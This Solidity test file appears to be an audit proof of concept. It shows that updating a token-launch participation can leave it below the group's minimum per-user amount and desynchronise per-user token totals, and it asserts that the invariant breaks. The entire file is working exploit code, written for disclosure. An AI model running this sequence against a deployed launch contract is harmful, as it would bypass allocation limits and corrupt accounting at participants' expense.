// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import {CurrencyConfig, LaunchGroupSettings, LaunchGroupStatus, ParticipationRequest, UpdateParticipationRequest} from "../../src/Types.sol";

contract Exploit_184_L01_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = user1;
        _attacker(attacker);

        bytes32 groupId = keccak256("exploitGroup");
        bytes32 prevId = keccak256("exploitPart1");
        bytes32 newId = keccak256("exploitPart2");
        bytes32 userId = keccak256("exploitUser");

        uint256 unit = 10 ** launch.tokenDecimals();
        uint256 minAmt = 500 * unit;

        _createGroup(groupId, minAmt, unit);
        _participate(groupId, prevId, userId, attacker, minAmt + 10);
        _update(groupId, prevId, newId, userId, attacker, minAmt - 1);

        uint256 storedTokenAmount = launch.getParticipationInfo(newId).tokenAmount;
        uint256 userTokens = launch.getUserTokensByLaunchGroup(groupId, userId);

        assertLt(storedTokenAmount, minAmt, "stored token amount below min");
        assertTrue(userTokens != storedTokenAmount, "user token accounting mismatch");

        // The min-allocation invariant is broken: a participation now exists below minTokenAmountPerUser.
        _impact("broken_invariant", 1);
    }

    function _createGroup(bytes32 groupId, uint256 minAmt, uint256 unit) private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 5e17, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * unit,
            minTokenAmountPerUser: minAmt,
            maxTokenAmountPerUser: 3000 * unit,
            status: LaunchGroupStatus.ACTIVE
        });

        vm.startPrank(manager);
        launch.createLaunchGroup(groupId, address(currency), cfg, settings);
        vm.stopPrank();
    }

    function _participate(
        bytes32 groupId,
        bytes32 participationId,
        bytes32 userId,
        address user,
        uint256 tokenAmount
    ) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: participationId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));
        uint256 currencyAmount = _getCurrencyAmount(groupId, address(currency), tokenAmount);

        vm.startPrank(user);
        currency.approve(address(launch), currencyAmount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update(
        bytes32 groupId,
        bytes32 prevId,
        bytes32 newId,
        bytes32 userId,
        address user,
        uint256 newTokenAmount
    ) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: user,
            tokenAmount: newTokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(user);
        launch.updateParticipation(req, sig);
    }
}
